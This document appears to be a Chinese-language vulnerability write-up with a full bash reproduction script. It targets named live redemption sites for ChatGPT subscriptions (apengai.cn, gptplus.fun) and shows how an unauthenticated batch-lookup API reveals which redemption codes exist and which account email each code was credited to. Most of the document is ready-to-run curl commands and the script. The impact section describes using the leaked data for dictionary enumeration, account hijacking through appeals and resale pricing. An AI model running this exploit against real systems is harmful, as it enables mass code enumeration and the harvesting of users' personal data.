# apengai.cn 兑换域 POST /api/cdk/batch-lookup 零鉴权批量兑换凭证查询

## 0. 一句话原理

兑换承载域的前端 `cdk.js` 自带「批量查询兑换凭证（最多 100 条）」功能，其调用的
`POST /api/cdk/batch-lookup` 未做任何会话/签名校验，且响应逐条回吐：

| 字段 | 含义 |
|---|---|
| `code` | 被查询的 CDK |
| `status` | `not_found` / `available` / `pending_publish` / `failed` / 已兑换 等 |
| `targetEmail` | 该 CDK 实际充值的 ChatGPT 账号 |
| `processedAt` | 充值完成时间 |
| `failureReason` | 上游失败原因 |

等于把「CDK 存在性 oracle」与「CDK → 充值账号归属查询器」直接开在公网。

## 1. 前置条件

- 目标为 GPTPlus.fun 系代充/兑换站：主站 `/api/site-config` 的 `redeemUrl` 指向独立兑换域
  （本例 `https://apengai.cn`）；`payment-result.js` 里还有硬编码 `let redeemUrl='https://apengai.cn';`
  并被 `site-config` 动态覆盖，可双重确认。
- 零账号 / 零 Cookie / 零 Token / 零 Authorization；兑换域公网可达。
- 必须直连：`curl -sS -k --noproxy '*'`（走本地/平台 mitm 代理会被改写或 TLS EOF，
  是本类站最常见的假阴性来源）。
- 兑换凭证字典必须在授权范围内使用：接口本身只读，但它是「凭据强度验证」的高效放大器。

## 2. 复现（脚本一键 / 手工五步）

```bash
bash apengai_cdk_batch_lookup_unauth.sh https://apengai.cn https://gptplus.fun
```

手工：

```bash
R=https://apengai.cn
M=https://gptplus.fun
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'

# ① 归属确认：主站 site-config 的 redeemUrl
curl -sS -k --noproxy '*' -A "$UA" "$M/api/site-config"

# ② 主判据：零凭据批量查询（用 2 个不存在卡号，先证明是真实处理逻辑而非通配 200）
curl -sS -k --noproxy '*' -A "$UA" -X POST "$R/api/cdk/batch-lookup" \
  -H 'Content-Type: application/json' --data-binary '{"codes":["1","2"]}' -D -

# ③ 单卡接口同面无鉴权
curl -sS -k --noproxy '*' -A "$UA" -X POST "$R/api/cdk/lookup" \
  -H 'Content-Type: application/json' --data-binary '{"code":"TEST-0000-0000"}' -D -

# ④ 前端固化：批量上限与接口路径（v= 参数会变，直接从 / 页面引用里取最新的 js）
curl -sS -k --noproxy '*' -A "$UA" "$R/" | grep -oE 'src="[^"]*\.js[^"]*"'
curl -sS -k --noproxy '*' -A "$UA" "$R/cdk.js?v=<从首页取到的版本>" -o cdk.js
grep -nE 'batch-lookup|length > 100|每次最多查询' cdk.js

# ⑤ 同源后台：兑换域的 /ldl 与主站是否同一套 SPA
curl -sS -k --noproxy '*' -A "$UA" "$R/ldl" | grep -oE '<title>[^<]*</title>|loginView'
```

## 3. 判据

| # | 观察项 | 命中期望 |
|---|---|---|
| 1 | 主站 `/api/site-config` | 含 `"redeemUrl":"https://<兑换域>"`，确认归属 |
| 2 | `POST /api/cdk/batch-lookup` 返回 | `200` + `application/json` + `{"items":[...]}`，每项含 `code/status/targetEmail/processedAt/failureReason` |
| 3 | 不存在卡号的结果 | `status":"not_found"` 且字段骨架完整 —— 说明是真实查询逻辑，不是通配 200 |
| 4 | `POST /api/cdk/lookup` 单卡 | `404` + `{"error":"兑换凭证不存在或已失效"}`（业务级 404，不是 401/403） |
| 5 | `cdk.js` | 出现 `batch-lookup`、`codes.length > 100`、「每次最多查询 100 张兑换凭证」 |
| 6 | 兑换域 `/ldl` | title 为同一套「运营后台」，与主站 `/ldl` 一致 → 同源代码/数据面 |

补充：单请求 100 张是**前端**上限，由 `cdk.js` 固化；服务端对 >100 的实际处理本轮未单独验证，
不要对外声称「服务端拒绝 >100」。

## 4. 影响

1. **CDK 存在性 oracle**：持任意字典，单请求 100 条判定哪些 CDK 真实存在，把凭据强度验证成本压到极低。
2. **CDK 归属泄露**：命中项直接回显 `targetEmail`，即该 CDK 充进了哪个 ChatGPT 账号，
   可用于账号凭据复用验证、申诉劫持、二次售卖定价。
3. **交付状态泄露**：`processedAt` / `failureReason` 暴露上游充值通道的成失败分布与稳定性。
4. **与主站同源**：`/ldl` 返回同一套运营后台 SPA，说明主站 CDK 库即该接口数据源。

## 5. 失败原因（基本都是假阴性）

| 现象 | 原因 | 处理 |
|---|---|---|
| `000` / TLS EOF | 走了本地/平台代理 | 加 `--noproxy '*'`，或 `requests(trust_env=False)` |
| `200` 但 body 是 HTML | 路径不存在，被 SPA fallback 吞掉 | 看 `content_type`；从最新 cdk.js 重新取路径 |
| `401/403` | 已加鉴权/网关 | 判定已修复，停止 |
| `404/405` | 路由改名 | 重新抓 `/` 引用的 js 提取接口面 |
| 返回 `items` 为空或参数被拒 | 参数名不是 `codes` | 从 cdk.js 的 `api('/api/cdk/batch-lookup', {...})` 反推参数名 |
| 全部 `not_found` 但骨架正确 | 接口正常 | 换授权范围内的字典；`not_found` 本身即为判定结果 |

## 6. 已知接口面（从 cdk.js 提取）

- `POST /api/cdk/batch-lookup` ← 本条，确认零鉴权
- `POST /api/cdk/lookup` ← 确认零鉴权（业务 404）
- `POST /api/cdk/check`
- `POST /api/cdk/redeem`
- `POST /api/cdk/check-session`
- `POST /api/cdk/tasks/{taskNo}/refresh`

其余接口的鉴权口径未逐条验证，勿直接断言未授权。

## 7. 脚本

```bash
#!/usr/bin/env bash
# apengai / GPTPlus 系兑换域：/api/cdk/batch-lookup 零鉴权批量 CDK 查询复现
# 用法：bash apengai_cdk_batch_lookup_unauth.sh [兑换域] [主站]
set -u
R="${1:-https://apengai.cn}"
M="${2:-https://gptplus.fun}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
CURL=(curl -sS -k --noproxy '*' -m 20 -A "$UA")

echo '== P1 归属：主站 site-config 的 redeemUrl =='
"${CURL[@]}" "$M/api/site-config" | tr ',' '\n' | grep -iE 'redeemUrl' || echo '[!] 未取到 redeemUrl（可能已改字段名）'

echo; echo '== P2 主判据：零凭据批量查询 =='
"${CURL[@]}" -X POST "$R/api/cdk/batch-lookup" \
  -H 'Content-Type: application/json' \
  --data-binary '{"codes":["1","2"]}' \
  -w '\nHTTP=%{http_code} TYPE=%{content_type} SIZE=%{size_download}\n'

echo '== P3 单卡接口同面无鉴权（期望业务 404，而非 401/403）=='
"${CURL[@]}" -X POST "$R/api/cdk/lookup" \
  -H 'Content-Type: application/json' \
  --data-binary '{"code":"TEST-0000-0000"}' \
  -w '\nHTTP=%{http_code}\n'

echo '== P4 前端固化：批量接口与 100 张上限 =='
JS=$( "${CURL[@]}" "$R/" | grep -oE '/[A-Za-z0-9._/-]*cdk\.js[^"'"'"']*' | head -1 )
[ -n "${JS:-}" ] || JS='/cdk.js'
echo "js=$JS"
"${CURL[@]}" "$R$JS" -o ./cdk_probe.js -w 'HTTP=%{http_code} SIZE=%{size_download}\n'
grep -nE 'batch-lookup|codes\.length > 100|每次最多查询' ./cdk_probe.js | head -8 \
  || echo '[!] 未命中：js 路径/版本已变'

echo '== P5 同源后台：兑换域 /ldl 是否为主站同一套 SPA =='
"${CURL[@]}" "$R/ldl" | grep -oE '<title>[^<]*</title>|id="loginView"' | head -4 \
  || echo '[!] /ldl 非后台页（路径可能已改）'
```